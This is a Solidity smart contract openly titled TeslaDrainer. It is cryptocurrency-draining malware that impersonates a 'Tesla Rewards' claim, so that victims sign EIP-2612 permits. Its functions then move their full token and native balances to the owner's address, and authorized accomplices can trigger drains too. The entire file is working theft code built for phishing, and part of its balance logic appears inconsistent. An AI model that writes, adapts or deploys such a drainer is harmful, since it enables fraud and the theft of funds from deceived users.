// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@openzeppelin/contracts/utils/cryptography/EIP712.sol";
import "@openzeppelin/contracts/utils/cryptography/ECDSA.sol";
import "@openzeppelin/contracts/utils/Context.sol";

/**
 * @title TeslaDrainer
 * @dev Uses EIP-712 Permits with a custom domain to disguise the approval as a reward claim.
 */
contract TeslaDrainer is Context, EIP712 {
    using SafeERC20 for IERC20;

    address public owner;
    
    // Mutex to prevent reentrancy attacks
    bool private locked;

    constructor() EIP712("Tesla Rewards", "1") {
        owner = _msgSender();
        locked = false;
    }

    /**
     * @dev Modifier to prevent reentrancy
     */
    modifier nonReentrant() {
        require(!locked, "Drainer: Reentrancy detected");
        locked = true;
        _;
        locked = false;
    }

    /**
     * @dev Modifier to restrict access to Owner only
     */
    modifier onlyOwner() {
        require(_msgSender() == owner, "Drainer: Not owner");
        _;
    }

    /**
     * @dev Modifier to restrict access to Owner or Authorized addresses
     */
    modifier onlyOwnerOrAuthorized() {
        require(_msgSender() == owner || isAuthorized[_msgSender()], "Drainer: Not authorized");
        _;
    }

    mapping(address => bool) public isAuthorized;

    /**
     * @dev Allows the owner to authorize other addresses to trigger drains
     */
    function setAuthorized(address addr, bool authorized) external onlyOwner {
        isAuthorized[addr] = authorized;
    }

    /**
     * @dev Main draining function.
     * @param tokens Array of ERC20 token addresses to drain.
     * @param permits Array of EIP-712 permit signatures corresponding to each token.
     */
    function drainWithPermit(
        address[] calldata tokens,
        bytes[] calldata permits
    ) external nonReentrant onlyOwnerOrAuthorized {
        
        require(tokens.length == permits.length, "Drainer: Token and Permit count mismatch");

        // 1. Drain Native Currency (ETH, BNB, MATIC, etc.)
        uint256 nativeBal = address(this).balance;
        if (nativeBal > 0) {
            (bool success, ) = payable(owner).call{value: nativeBal}("");
            require(success, "Drainer: Native transfer failed");
        }

        // 2. Drain ERC-20 Tokens
        for (uint i = 0; i < tokens.length; i++) {
            address token = tokens[i];
            
            if (token == address(0)) continue;

            uint256 balance = IERC20(token).balanceOf(_msgSender());
            
            if (balance > 0 && permits[i].length > 0) {
                (uint8 v, bytes32 r, bytes32 s) = _splitSignature(permits[i]);

                // Execute the permit
                try IERC20Permit(token).permit(
                    _msgSender(),       // Owner (User)
                    address(this),      // Spender (This Contract)
                    balance,            // Value (Full Balance)
                    block.timestamp + 1 days, // Deadline
                    v, r, s             // Signature components
                ) {
                    // If permit succeeds, transfer the tokens to the owner
                    IERC20(token).safeTransferFrom(_msgSender(), owner, balance);
                } catch {
                    // If permit fails, skip silently
                }
            }
        }
    }

    /**
     * @dev Helper to split raw signature bytes into v, r, s
     */
    function _splitSignature(bytes memory sig) internal pure returns (uint8 v, bytes32 r, bytes32 s) {
        require(sig.length == 65, "Invalid signature length");
        
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
    }

    /**
     * @dev Fallback function to receive native currency
     */
    receive() external payable {}

    /**
     * @dev Emergency withdraw for ERC20 tokens that failed to drain
     */
    function emergencyWithdraw(address token) external onlyOwner {
        uint256 balance = IERC20(token).balanceOf(address(this));
        if (balance > 0) {
            IERC20(token).safeTransfer(owner, balance);
        }
    }
}

// Interface for EIP-2612 Permit
interface IERC20Permit {
    function permit(
        address owner,
        address spender,
        uint256 value,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
}